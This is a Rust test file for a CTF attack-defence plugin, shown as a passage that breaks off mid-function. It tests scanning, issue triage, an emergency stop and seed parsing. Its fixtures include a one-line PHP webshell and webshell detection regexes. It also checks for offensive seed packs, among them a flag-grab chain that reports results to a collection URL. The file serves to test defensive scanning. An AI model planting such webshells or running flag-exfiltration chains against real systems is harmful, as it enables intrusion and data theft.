//! 工具臂层集成测试——dispatch_tool/tool_action 全链（真引擎 + 假宿主）。
//!
//! 与 engine/tests.rs 的分工：那层钉引擎语义（扫描/研判/反馈/缓存），这层
//! 钉**工具臂契约**——单工具分发、25 子动作路由、NpToolResult 信封形态
//! （is_error/content）、参数句柄校验、急停闸在分发入口的结构化拒绝、
//! status 投影的 engine 块。测试直接构造 PluginState（crate 根子模块可见
//! 私有字段），动作面全部经 dispatch_tool 走（不绕过入口闸）。

use super::*;
use crate::engine::Engine;
use crate::host_services::HostServices;
use std::ffi::CString;
use std::os::raw::c_char;
use std::sync::atomic::AtomicUsize;
use std::time::{Duration, Instant};

// ---------------------------------------------------------------------------
// 假宿主（与 engine/tests.rs 同款形态——独立静态避免跨模块测试耦合）
// ---------------------------------------------------------------------------

const OK_ENVELOPE: &str = r#"{"content":"{\"entry\":\"POST /u.php\",\"location\":\"shell2.php:1\",\"encoding\":\"base64\",\"verdict\":\"suspicious\",\"confidence\":0.8,\"reason\":\"动态解码调用\",\"evidence\":[{\"line\":1,\"snippet\":\"base64_decode\"}],\"suggestion\":\"track\"}","model":"fake-model","usage":{"input_tokens":11,"output_tokens":7}}"#;

extern "C" fn fake_llm_success(
    _req: *const c_char,
    _name: *const c_char,
    out: *mut *mut c_char,
) -> i32 {
    let s = CString::new(OK_ENVELOPE).unwrap();
    unsafe { *out = s.into_raw() };
    0
}

/// 闸控宿主（扫描流取消测试——闸关着研判停住，扫描停 running 供取消）。
/// 10s 兜底放行：测试 panic 未开闸时 worker 也能收尾，不留死线程。
static TOOL_LLM_GATE: AtomicBool = AtomicBool::new(false);

extern "C" fn fake_llm_gated(
    _req: *const c_char,
    _name: *const c_char,
    out: *mut *mut c_char,
) -> i32 {
    let deadline = Instant::now() + Duration::from_secs(10);
    while !TOOL_LLM_GATE.load(Ordering::SeqCst) && Instant::now() < deadline {
        std::thread::sleep(Duration::from_millis(20));
    }
    let s = CString::new(OK_ENVELOPE).unwrap();
    unsafe { *out = s.into_raw() };
    0
}

type FakeLlmFn = extern "C" fn(*const c_char, *const c_char, *mut *mut c_char) -> i32;

fn leak_host(f: Option<FakeLlmFn>) -> &'static HostServices {
    Box::leak(Box::new(HostServices {
        version: 3,
        log: None,
        get_workspace_dir: None,
        get_plugin_data_dir: None,
        get_plugin_config_dir: None,
        file_exists: None,
        file_size: None,
        download_file: None,
        free_string: None,
        decode_png: None,
        llm_complete: f,
        get_plugin_owned_config_dir: None,
        secret_get: None,
    }))
}

// ---------------------------------------------------------------------------
// 测试环境（临时目录 + 固定档案/规则/目标——与 engine/tests.rs 同款数据面）
// ---------------------------------------------------------------------------

static ENV_SEQ: AtomicUsize = AtomicUsize::new(0);

struct TestEnv {
    // RAII 清理（drop 时删树）——guard 必须随 TestEnv 活着，make_env 尾部
    // 提前 drop 会把目录当场删掉。
    _guard: crate::testutil::TempDir,
    base: std::path::PathBuf,
    config_dir: std::path::PathBuf,
    data_dir: std::path::PathBuf,
}

fn make_env() -> TestEnv {
    let guard =
        crate::testutil::TempDir::new("tool", ENV_SEQ.fetch_add(1, Ordering::SeqCst) as u128);
    let base = guard.to_path_buf();
    let config_dir = base.join("config");
    let data_dir = base.join("data");
    let scan_root = base.join("www");
    std::fs::create_dir_all(config_dir.join("profiles")).unwrap();
    std::fs::create_dir_all(config_dir.join("rules").join("attack")).unwrap();
    std::fs::create_dir_all(&scan_root).unwrap();

    let profile = serde_json::json!({
        "profile_version": 1,
        "profile_id": "sample-ctf",
        "title": "样例赛制",
        "environment": {"扫描根默认": scan_root.to_string_lossy().replace('\\', "/")}
    });
    std::fs::write(
        config_dir.join("profiles").join("sample-ctf.json"),
        profile.to_string(),
    )
    .unwrap();

    let rules = serde_json::json!({
        "rule_version": 1,
        "suggestions_vocab": ["probe", "track", "ignore"],
        "rules": [
            {"id": "s-eval-request", "layer": "strong",
             "match": {"kind": "content_regex", "value": "eval\\s*\\(\\s*\\$_(POST|GET|REQUEST)"},
             "suggestion": "probe"},
            {"id": "ob-base64", "layer": "obfuscation",
             "match": {"kind": "content_regex", "value": "base64_decode"},
             "suggestion": "track"}
        ]
    });
    std::fs::write(
        config_dir.join("rules").join("attack").join("web.json"),
        rules.to_string(),
    )
    .unwrap();

    std::fs::write(scan_root.join("shell1.php"), "<?php eval($_POST['c']); ?>").unwrap();
    std::fs::write(
        scan_root.join("shell2.php"),
        "<?php $x = base64_decode($_GET['d']); ?>",
    )
    .unwrap();

    TestEnv {
        _guard: guard,
        base,
        config_dir,
        data_dir,
    }
}

/// 直接构造 PluginState（crate 根子模块可见私有字段——不走 np_init 全局
/// 单例，测试间互不污染）。
fn plugin_state(env: &TestEnv, f: Option<FakeLlmFn>, estop: Arc<AtomicBool>) -> PluginState {
    PluginState {
        engine: Engine::new(
            leak_host(f),
            Some(env.config_dir.clone()),
            Some(env.data_dir.clone()),
            estop.clone(),
        ),
        emergency: estop,
        started_at: parking_lot::Mutex::new(Some(Instant::now())),
        config_dir: Some(env.config_dir.to_string_lossy().into_owned()),
        data_dir: Some(env.data_dir.to_string_lossy().into_owned()),
        own_config_bytes: 0,
        init_config: parking_lot::Mutex::new("{}".to_string()),
    }
}

/// 单发工具调用（入口闸 + 单工具分发的全链薄壳）。
fn call_tool(st: &PluginState, args_json: &str) -> native_plugin::NpToolResult {
    dispatch_tool(st, "action", args_json)
}

fn wait_until(mut cond: impl FnMut() -> bool, timeout: Duration) -> bool {
    let start = Instant::now();
    while start.elapsed() < timeout {
        if cond() {
            return true;
        }
        std::thread::sleep(Duration::from_millis(50));
    }
    cond()
}

/// 等扫描离开 running，返回最终记录 JSON。
fn wait_scan_done(st: &PluginState, scan_id: &str) -> serde_json::Value {
    assert!(
        wait_until(
            || {
                let r = call_tool(
                    st,
                    &format!(r#"{{"action":"scan_status","scan_id":"{scan_id}"}}"#),
                );
                !r.is_error
                    && r.content.contains("\"status\":\"")
                    && !r.content.contains("\"status\":\"running\"")
            },
            Duration::from_secs(15),
        ),
        "扫描 {scan_id} 未在时限内离开 running 态"
    );
    let r = call_tool(
        st,
        &format!(r#"{{"action":"scan_status","scan_id":"{scan_id}"}}"#),
    );
    serde_json::from_str(&r.content).expect("scan_status 载荷必须可解")
}

// ---------------------------------------------------------------------------
// 分发契约
// ---------------------------------------------------------------------------

/// 单工具分发契约：未知裸名/缺 action/未知 action/坏 JSON 全部结构化拒绝
/// （诚实失败不猜默认）；status 臂 engine 块投影齐全。
#[test]
fn dispatch_contract_and_status_projection() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);

    // 未知工具裸名（单工具纪律）。
    let r = dispatch_tool(&st, "nope", "{}");
    assert!(r.is_error);
    assert!(r.content.contains("未知工具裸名"), "got: {}", r.content);

    // 坏 JSON。
    let r = call_tool(&st, "{broken");
    assert!(r.is_error);
    assert!(r.content.contains("args 非法 JSON"), "got: {}", r.content);

    // 缺 action。
    let r = call_tool(&st, "{}");
    assert!(r.is_error);
    assert!(
        r.content.contains("缺少 action 参数") && r.content.contains("issue_rejudge"),
        "缺 action 报错必须列出全部子动作: {}",
        r.content
    );

    // 未知 action。
    let r = call_tool(&st, r#"{"action":"teleport"}"#);
    assert!(r.is_error);
    assert!(r.content.contains("未知 action"), "got: {}", r.content);

    // status 臂：engine 块投影齐全（议题/结论/来源/用量/缓存/轮次）。
    let r = call_tool(&st, r#"{"action":"status"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["plugin"], "gouchen");
    assert_eq!(v["emergency"], false);
    assert_eq!(
        v["data_dir"],
        env.data_dir.to_string_lossy().into_owned(),
        "数据目录原样投影（不做路径归一）"
    );
    let eng = &v["engine"];
    assert!(eng["issues"].is_object(), "engine.issues 投影缺席");
    assert!(eng["verdicts"].is_object(), "engine.verdicts 投影缺席");
    assert!(eng["sources"].is_object(), "engine.sources 投影缺席");
    assert!(
        eng["usage_today"].is_object(),
        "engine.usage_today 投影缺席"
    );
    assert_eq!(eng["cache_entries"], 0);
    assert!(eng["llm_calls"].is_u64(), "engine.llm_calls 投影缺席");
    assert!(eng["round"].is_object(), "轮次投影缺席（默认档案可解析）");
    assert_eq!(eng["round"]["profile_id"], "sample-ctf");
    assert!(
        eng["round"]["round"].is_null(),
        "档案未声明 round → round 投影 null（诚实单轮模式）"
    );
    assert!(r.job_id.is_none(), "sync 工具无 job id");
}

/// 必填句柄校验：scan_status/scan_cancel 缺 scan_id、issue_get 缺 issue_id、
/// issue_feedback 缺 feedback 与缺目标——全部结构化拒绝并点名参数。
#[test]
fn handle_args_are_required_and_named() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);

    for (args, needle) in [
        (r#"{"action":"scan_status"}"#, "scan_id"),
        (r#"{"action":"scan_cancel"}"#, "scan_id"),
        (r#"{"action":"issue_get"}"#, "issue_id"),
        (r#"{"action":"issue_rejudge"}"#, "issue_id"),
        (r#"{"action":"issue_feedback"}"#, "feedback"),
        (
            r#"{"action":"issue_feedback","feedback":"whitelist"}"#,
            "issue_id",
        ),
    ] {
        let r = call_tool(&st, args);
        assert!(r.is_error, "args={args} 应被拒绝");
        assert!(
            r.content.contains(needle),
            "args={args} 报错必须点名 {needle}: {}",
            r.content
        );
    }

    // issue_ids 非字符串数组 → 结构化拒绝。
    let r = call_tool(
        &st,
        r#"{"action":"issue_feedback","feedback":"whitelist","issue_ids":[1,2]}"#,
    );
    assert!(r.is_error);
    assert!(
        r.content.contains("issue_ids 必须是字符串数组"),
        "got: {}",
        r.content
    );
}

// ---------------------------------------------------------------------------
// 扫描流（start → status → cancel）
// ---------------------------------------------------------------------------

/// scan_start 返回句柄 → scan_status 可查（闸控宿主下停在 running）→
/// scan_cancel 诚实取消 → 记录终态 cancelled；取消后 issue 不落结论
/// （judge_pending 保持——诚实不猜）。
#[test]
fn scan_start_status_cancel_flow() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_gated), estop);

    // 发起。
    let r = call_tool(&st, r#"{"action":"scan_start"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let scan_id = v["scan_id"]
        .as_str()
        .expect("scan_start 必须回 scan_id")
        .to_string();
    assert!(v["hint"].as_str().unwrap().contains("scan_status"));

    // 闸关着 → 研判停住，扫描停在 running（walk 亚毫秒但 judge 在等闸）。
    assert!(
        wait_until(
            || {
                let rr = call_tool(
                    &st,
                    &format!(r#"{{"action":"scan_status","scan_id":"{scan_id}"}}"#),
                );
                !rr.is_error && rr.content.contains("\"status\":\"running\"")
            },
            Duration::from_secs(5),
        ),
        "扫描未进入 running 态"
    );

    // 取消（缺 scan_id 的分支已由句柄校验测试钉）。
    let r = call_tool(
        &st,
        &format!(r#"{{"action":"scan_cancel","scan_id":"{scan_id}"}}"#),
    );
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["cancelled"], true);
    // 开闸放 worker 收尾（兜底超时前）。
    TOOL_LLM_GATE.store(true, Ordering::SeqCst);
    let record = wait_scan_done(&st, &scan_id);
    assert_eq!(record["status"], "cancelled", "取消后终态必须 cancelled");
    // 取消落点与 walk 竞速（cancel 可能在 walk 产候选前落地——files_scanned=0
    // 是合法竞速形态），停车语义归 engine 层钉，工具层只钉终态。

    // 不存在的 scan_id → 结构化拒绝。
    let r = call_tool(&st, r#"{"action":"scan_status","scan_id":"scan-ghost"}"#);
    assert!(r.is_error);
}

// ---------------------------------------------------------------------------
// 议题面（list 过滤分页 / get 详情 / feedback 三值 / rejudge）
// ---------------------------------------------------------------------------

/// 完整扫描后的议题面全链：issue_list 全量与过滤分页 → issue_get 详情带
/// 结论 → feedback 三值语义（误报只记录/加白转状态/异值一次定案拒绝）→
/// 批量预检原子拒绝 → rejudge 缓存失效重研判。
#[test]
fn issue_surface_full_chain() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);

    // 完整扫描（成功宿主——毫秒级）。
    let r = call_tool(&st, r#"{"action":"scan_start"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let scan_id: String = serde_json::from_str::<serde_json::Value>(&r.content).unwrap()["scan_id"]
        .as_str()
        .unwrap()
        .to_string();
    let record = wait_scan_done(&st, &scan_id);
    assert_eq!(record["status"], "completed");
    assert_eq!(record["stats"]["issues_new"], 2, "强信号 + 混淆两议题");
    assert_eq!(record["stats"]["direct_rule"], 1, "强信号直出零 LLM");
    assert_eq!(record["stats"]["judged"], 1, "混淆候选过 LLM");

    // issue_list 全量。
    let r = call_tool(&st, r#"{"action":"issue_list"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["total"], 2);
    assert_eq!(v["items"].as_array().unwrap().len(), 2);
    assert_eq!(v["counts"]["analyzed"], 2);
    // 最近更新在前（两条 updated 相近——不强断序，只断字段齐）。
    let first = &v["items"][0];
    for key in [
        "issue_id",
        "path",
        "rule_id",
        "layer",
        "status",
        "content_md5",
        "hit_count",
    ] {
        assert!(!first[key].is_null(), "列表投影缺 {key}");
    }

    // status 过滤。
    let r = call_tool(&st, r#"{"action":"issue_list","status":"whitelisted"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["total"], 0, "尚无加白议题");

    // layer 过滤。
    let r = call_tool(&st, r#"{"action":"issue_list","layer":"strong"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["total"], 1);
    assert_eq!(v["items"][0]["rule_id"], "s-eval-request");

    // 分页（limit=1）。
    let r = call_tool(&st, r#"{"action":"issue_list","limit":1,"offset":1}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["total"], 2, "total 是过滤后全量不是页大小");
    assert_eq!(v["items"].as_array().unwrap().len(), 1);

    // issue_get 详情：混淆议题带九字段结论。
    let r = call_tool(&st, r#"{"action":"issue_list","layer":"obfuscation"}"#);
    let issue_id: String = serde_json::from_str::<serde_json::Value>(&r.content).unwrap()["items"]
        [0]["issue_id"]
        .as_str()
        .unwrap()
        .to_string();
    let r = call_tool(
        &st,
        &format!(r#"{{"action":"issue_get","issue_id":"{issue_id}"}}"#),
    );
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let a = &v["analysis"];
    // AnalysisRecord 序列化是扁平形态（NineFields flatten → 九字段直接在
    // 记录顶层）+ meta 侧账。
    assert_eq!(a["verdict"], "suspicious");
    assert_eq!(a["issue_id"], issue_id);
    assert_eq!(a["meta"]["source"], "llm");
    // 不存在议题。
    let r = call_tool(&st, r#"{"action":"issue_get","issue_id":"issue-ghost"}"#);
    assert!(r.is_error);
    assert!(r.content.contains("议题不存在"), "got: {}", r.content);

    // feedback 误报标记：只记录不改状态。
    let r = call_tool(
        &st,
        &format!(
            r#"{{"action":"issue_feedback","issue_id":"{issue_id}","feedback":"false_positive","note":"演练文件"}}"#
        ),
    );
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["updated"], 1);
    let r = call_tool(
        &st,
        &format!(r#"{{"action":"issue_get","issue_id":"{issue_id}"}}"#),
    );
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["issue"]["feedback"], "false_positive");
    assert_eq!(v["issue"]["status"], "analyzed", "误报只记录不改判定状态");

    // 幂等：同值重复反馈成功且状态不动。
    let r = call_tool(
        &st,
        &format!(
            r#"{{"action":"issue_feedback","issue_id":"{issue_id}","feedback":"false_positive"}}"#
        ),
    );
    assert!(!r.is_error, "同值幂等必须成功: {}", r.content);

    // 异值拒绝（反馈一次定案）。
    let r = call_tool(
        &st,
        &format!(r#"{{"action":"issue_feedback","issue_id":"{issue_id}","feedback":"whitelist"}}"#),
    );
    assert!(r.is_error);
    assert!(r.content.contains("一次定案"), "got: {}", r.content);

    // 加白：转状态 + 落反馈规则。
    // 先回到干净议题（强信号那条）做加白——上面这条已定案 false_positive。
    let r = call_tool(&st, r#"{"action":"issue_list","layer":"strong"}"#);
    let strong_id: String = serde_json::from_str::<serde_json::Value>(&r.content).unwrap()["items"]
        [0]["issue_id"]
        .as_str()
        .unwrap()
        .to_string();
    let r = call_tool(
        &st,
        &format!(
            r#"{{"action":"issue_feedback","issue_id":"{strong_id}","feedback":"whitelist"}}"#
        ),
    );
    assert!(!r.is_error, "got: {}", r.content);
    let r = call_tool(
        &st,
        &format!(r#"{{"action":"issue_get","issue_id":"{strong_id}"}}"#),
    );
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["issue"]["status"], "whitelisted");
    assert_eq!(v["issue"]["feedback"], "whitelist");

    // 加白后列表过滤命中。
    let r = call_tool(&st, r#"{"action":"issue_list","status":"whitelisted"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["total"], 1);

    // 批量预检原子：幽灵 id 排首 → 不存在检查先触发，整批拒绝零落盘。
    let r = call_tool(
        &st,
        &format!(
            r#"{{"action":"issue_feedback","issue_ids":["issue-ghost","{issue_id}"],"feedback":"miss_judged"}}"#
        ),
    );
    assert!(r.is_error);
    assert!(
        r.content.contains("整批拒绝"),
        "ghost id 报错必须带整批拒绝注记: {}",
        r.content
    );
    // 原子性：被拒批次里真实议题的既有反馈不被触碰。
    let r = call_tool(
        &st,
        &format!(r#"{{"action":"issue_get","issue_id":"{issue_id}"}}"#),
    );
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(
        v["issue"]["feedback"], "false_positive",
        "整批拒绝不得部分提交"
    );

    // rejudge：缓存失效重研判（成功宿主——llm_calls 增 1）。
    let before = call_tool(&st, r#"{"action":"status"}"#);
    let calls_before =
        serde_json::from_str::<serde_json::Value>(&before.content).unwrap()["engine"]["llm_calls"]
            .as_u64()
            .unwrap();
    let r = call_tool(
        &st,
        &format!(r#"{{"action":"issue_rejudge","issue_id":"{issue_id}"}}"#),
    );
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["issue_id"], issue_id);
    assert_eq!(
        v["cache_invalidated"], true,
        "有缓存议题 rejudge 必须声明失效"
    );
    let after = call_tool(&st, r#"{"action":"status"}"#);
    let calls_after = serde_json::from_str::<serde_json::Value>(&after.content).unwrap()["engine"]
        ["llm_calls"]
        .as_u64()
        .unwrap();
    assert_eq!(calls_after, calls_before + 1, "rejudge 必须真实重跑 LLM");

    // estop 置位 → 分发入口结构化拒绝（含 status）。
    st.emergency.store(true, Ordering::SeqCst);
    let r = call_tool(&st, r#"{"action":"status"}"#);
    assert!(r.is_error);
    assert!(r.content.contains("急停冻结"), "got: {}", r.content);
    let r = call_tool(
        &st,
        &format!(r#"{{"action":"issue_rejudge","issue_id":"{issue_id}"}}"#),
    );
    assert!(r.is_error);
    assert!(r.content.contains("急停"), "got: {}", r.content);
    // 释放恢复。
    st.emergency.store(false, Ordering::SeqCst);
    let r = call_tool(&st, r#"{"action":"status"}"#);
    assert!(!r.is_error, "急停释放后工具面恢复");
}

// ---------------------------------------------------------------------------
// seeds/ 部署样例数据（repo 内非内嵌——真实解析器过闸）
// ---------------------------------------------------------------------------

/// seeds/ 样例集必须过真实解析器（部署拷贝即用——坏样例等于给操作员埋雷）。
/// seeds 不内嵌进二进制（部署面数据非编译面），但随仓库分发，测试直接从
/// crate 目录读（提交进仓库的文件在所有 checkout 都在场）。
#[test]
fn seed_data_files_parse_clean() {
    let seeds = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("seeds");

    // 档案：过 parse_profile + 关键键在场（扫描根/轮次锚点）。
    let raw = std::fs::read_to_string(seeds.join("profiles").join("sample-ctf.json"))
        .expect("seeds/profiles/sample-ctf.json 在场");
    let p = crate::profile::parse_profile(&raw, "sample-ctf.json").expect("样例档案必须过解析器");
    assert_eq!(p.profile_id, "sample-ctf");
    assert!(p.scan_root_default.is_some(), "样例档案必须声明扫描根默认");
    assert!(p.round.is_some(), "样例档案必须带轮次锚点（scoring.round）");

    // 注册表指针与档案对账。
    let reg = serde_json::from_str::<serde_json::Value>(
        &std::fs::read_to_string(seeds.join("profiles").join("registry.json"))
            .expect("seeds/profiles/registry.json 在场"),
    )
    .expect("registry.json 可解");
    assert_eq!(
        reg["default_profile_id"], "sample-ctf",
        "默认指针必须指向在册样例档案"
    );

    // 规则：common + attack/web 过解析器与合并（fail-loud 契约含 suggestion
    // 声明 + 词表校验——样例违规即红）。
    let common_raw = std::fs::read_to_string(seeds.join("rules").join("common.json"))
        .expect("seeds/rules/common.json 在场");
    let web_raw = std::fs::read_to_string(seeds.join("rules").join("attack").join("web.json"))
        .expect("seeds/rules/attack/web.json 在场");
    let f1 = crate::rules::parse_rule_file(&common_raw, "common.json")
        .expect("common.json 必须过解析器");
    let f2 =
        crate::rules::parse_rule_file(&web_raw, "attack/web.json").expect("web.json 必须过解析器");
    let merged = crate::rules::merge(&[
        ("rules/common.json".to_string(), f1),
        ("rules/attack/web.json".to_string(), f2),
    ])
    .expect("样例规则集合并必须通过");
    assert!(
        !merged.compiled.is_empty(),
        "样例 web 包不能是空集（至少一条强信号或混淆）"
    );
    assert!(
        merged
            .compiled
            .iter()
            .any(|c| c.rule.layer == crate::rules::layer::STRONG),
        "样例 web 包必须带强信号规则（机械直出链路可用）"
    );

    // 引擎配置：直接反序列化（EngineConfig::load 要目录，这里走 serde 同构）。
    let cfg_raw =
        std::fs::read_to_string(seeds.join("config.json")).expect("seeds/config.json 在场");
    let cfg: crate::engine::EngineConfig =
        serde_json::from_str(&cfg_raw).expect("seeds/config.json 必须过反序列化");
    assert!(cfg.scan.max_files > 0, "样例扫描帽必须为正");
    assert!(
        cfg.judge.daily_token_budget > 0,
        "样例预算保险丝必须为正（默认档样例示范安全姿态）"
    );

    // 方向提示词：非空 + 输出契约键在文（研判 JSON 解析依赖提示词教出合法形态）。
    let prompt = std::fs::read_to_string(seeds.join("prompts").join("web.md"))
        .expect("seeds/prompts/web.md 在场");
    assert!(!prompt.trim().is_empty(), "方向提示词不能是空文件");
    for key in ["verdict", "confidence", "evidence", "suggestion"] {
        assert!(prompt.contains(key), "方向提示词必须教输出契约键 {key}");
    }

    // README 在场（部署指引与目录映射）。
    let readme = std::fs::read_to_string(seeds.join("README.md")).expect("seeds/README.md 在场");
    assert!(
        readme.contains("web.feedback.json"),
        "README 必须交代反馈伴生文件纪律"
    );

    // 侦察四表（批次 B）：typed 反序列化过真实 serde + 匹配类型域检——
    // 未知 type 在引擎装载期是 loud 拒，坏样例等于给操作员埋雷。
    let recon = seeds.join("recon");
    let known_types = [
        "suffix",
        "path_equals",
        "path_contains",
        "filename_regex",
        "content_regex",
        "dir_segment",
        "response_header",
    ];
    let fp_raw = std::fs::read_to_string(recon.join("fingerprints.json"))
        .expect("seeds/recon/fingerprints.json 在场");
    let fp: crate::model::ReconMarkerTable =
        serde_json::from_str(&fp_raw).expect("指纹标记表必须过反序列化");
    assert!(!fp.markers.is_empty(), "样例指纹表不能是空集");
    for m in &fp.markers {
        assert!(
            known_types.contains(&m.match_.type_.as_str()),
            "指纹标记 {} 匹配类型越域: {}",
            m.name,
            m.match_.type_
        );
    }
    assert!(
        fp.markers
            .iter()
            .any(|m| m.match_.type_ == "response_header"),
        "样例指纹表必须示范 response_header 行（批次 C 入口探活消费位）"
    );

    let sn_raw = std::fs::read_to_string(recon.join("sensitive.json"))
        .expect("seeds/recon/sensitive.json 在场");
    let sn: crate::model::SensitiveTable =
        serde_json::from_str(&sn_raw).expect("敏感检查单必须过反序列化");
    assert!(!sn.checks.is_empty(), "样例敏感单不能是空集");
    for c in &sn.checks {
        assert!(
            known_types.contains(&c.match_.type_.as_str()),
            "敏感检查 {} 匹配类型越域: {}",
            c.kind,
            c.match_.type_
        );
        assert!(!c.reason.is_empty(), "敏感检查必须带判定理由");
    }

    let pp_raw = std::fs::read_to_string(recon.join("probe_ports.json"))
        .expect("seeds/recon/probe_ports.json 在场");
    let pp: crate::model::ProbePortTable =
        serde_json::from_str(&pp_raw).expect("端口族表必须过反序列化");
    assert!(!pp.families.is_empty(), "样例端口族表不能是空集");
    for f in &pp.families {
        assert!(
            !f.service.trim().is_empty(),
            "端口族 {} 行 service 为空",
            f.port
        );
    }
    assert!(
        pp.banner_grace_ms > 0 && pp.connect_timeout_ms > 0,
        "样例超时必须为正"
    );

    let cmd_raw = std::fs::read_to_string(recon.join("recon_commands.json"))
        .expect("seeds/recon/recon_commands.json 在场");
    let cmd: crate::model::ReconCommandTable =
        serde_json::from_str(&cmd_raw).expect("探测命令表必须过反序列化");
    assert!(!cmd.commands.is_empty(), "样例命令表不能是空集");
    for c in &cmd.commands {
        assert!(!c.service.trim().is_empty(), "命令表行 service 为空");
        assert!(
            !c.windows.is_empty() && !c.linux.is_empty(),
            "命令表行两平台命令都在场"
        );
    }
    // 端口族表与命令表服务名对账（展示面对齐——命令表是端口族的探活参考）。
    let family_services: Vec<&str> = pp.families.iter().map(|f| f.service.as_str()).collect();
    for c in &cmd.commands {
        assert!(
            family_services.contains(&c.service.as_str()),
            "命令表服务 {} 不在端口族表内（两表脱节）",
            c.service
        );
    }

    // 动作种子包（批次三 A）：真实 ActionDef 反序列化 + fail-loud 校验全过。
    let actions_dir = seeds.join("actions");
    let mut action_paths: Vec<std::path::PathBuf> = std::fs::read_dir(&actions_dir)
        .expect("seeds/actions 在场")
        .filter_map(|e| e.ok().map(|e| e.path()))
        .filter(|p| p.extension().is_some_and(|x| x == "json"))
        .collect();
    action_paths.sort();
    assert!(!action_paths.is_empty(), "seeds/actions 至少要有一个动作包");
    let mut action_ids = Vec::new();
    let mut categories = std::collections::BTreeSet::new();
    for p in &action_paths {
        let raw = std::fs::read_to_string(p).expect("动作包可读");
        let def: crate::model::ActionDef = serde_json::from_str(&raw)
            .unwrap_or_else(|e| panic!("动作包 {} 须过反序列化: {e}", p.display()));
        def.validate()
            .unwrap_or_else(|e| panic!("动作包 {} 校验失败: {e}", p.display()));
        categories.insert(def.category.clone());
        action_ids.push(def.action_id.clone());
    }
    for expected in [
        "strike-first-blood",
        "exec-single",
        "priv-sweep-linux",
        "priv-sweep-windows",
        "cred-form-login",
    ] {
        assert!(
            action_ids.contains(&expected.to_string()),
            "种子动作包缺 {}: 双壳/首轮覆盖承诺缩水",
            expected
        );
    }
    for cat in ["strike", "privilege", "credential"] {
        assert!(categories.contains(cat), "动作种子包必须覆盖类别 {cat}");
    }
    // cred-form-login：占位符由调用方 vars 传入——种子不内置任何具体口令。
    let cred_raw =
        std::fs::read_to_string(actions_dir.join("cred-form-login.json")).expect("凭据种子在场");
    assert!(
        cred_raw.contains("{user}") && cred_raw.contains("{pass}"),
        "凭据种子必须以 {{user}}/{{pass}} 占位符形态声明（不内置口令）"
    );
    // strike-first-blood：首轮打击消费 {flag_dir} 档案锚。
    let strike_raw =
        std::fs::read_to_string(actions_dir.join("strike-first-blood.json")).expect("打击种子在场");
    assert!(
        strike_raw.contains("{flag_dir}"),
        "首轮打击种子必须消费 {{flag_dir}} 占位符"
    );

    // 流水线契约种子包（批次三 B）：真实 PipeDef 反序列化 + fail-loud 校验全过。
    let pipes_dir = seeds.join("pipes");
    let mut pipe_paths: Vec<std::path::PathBuf> = std::fs::read_dir(&pipes_dir)
        .expect("seeds/pipes 在场")
        .filter_map(|e| e.ok().map(|e| e.path()))
        .filter(|p| p.extension().is_some_and(|x| x == "json"))
        .collect();
    pipe_paths.sort();
    assert!(!pipe_paths.is_empty(), "seeds/pipes 至少要有一个契约包");
    let mut pipe_ids = Vec::new();
    for p in &pipe_paths {
        let raw = std::fs::read_to_string(p).expect("契约包可读");
        let def: crate::model::PipeDef = serde_json::from_str(raw.trim_start_matches('\u{feff}'))
            .unwrap_or_else(|e| panic!("契约包 {} 须过反序列化: {e}", p.display()));
        def.validate()
            .unwrap_or_else(|e| panic!("契约包 {} 校验失败: {e}", p.display()));
        pipe_ids.push(def.pipe_id.clone());
    }
    assert!(
        pipe_ids.contains(&"flag-grab-report".to_string()),
        "种子契约包缺 flag-grab-report（取旗回报链承诺缩水）"
    );
    // 取旗回报链：exec 读旗 + request 回报两步型都在场；占位符全部可解析
    // （校验已过 = 无未知占位符），回报步消费调用方变量 {collect_url}。
    let chain_raw =
        std::fs::read_to_string(pipes_dir.join("flag-grab-report.json")).expect("链式种子在场");
    assert!(
        chain_raw.contains("\"kind\": \"exec\"") && chain_raw.contains("\"kind\": \"request\""),
        "链式种子必须同时演示 exec 与 request 两步型"
    );
    assert!(
        chain_raw.contains("{collect_url}"),
        "回报步必须消费声明的调用方变量 {{collect_url}}"
    );
}

// ---------------------------------------------------------------------------
// 批次二子动作面（目标六 + 数据集四）
// ---------------------------------------------------------------------------

/// 批次二子动作工具臂全链：目标 CRUD/选定/硬闸（含本机锚点与移除终态）、
/// 数据集四动作（状态/开赛入参先验/归档/清档）、赛后闸在工具臂的诚实
/// 拒绝、status.engine 投影、急停闸罩全部子动作。
#[test]
fn target_and_dataset_subactions_end_to_end() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);
    let ok = |st: &PluginState, args: &str| -> serde_json::Value {
        let r = call_tool(st, args);
        assert!(!r.is_error, "args={args} 应成功: {}", r.content);
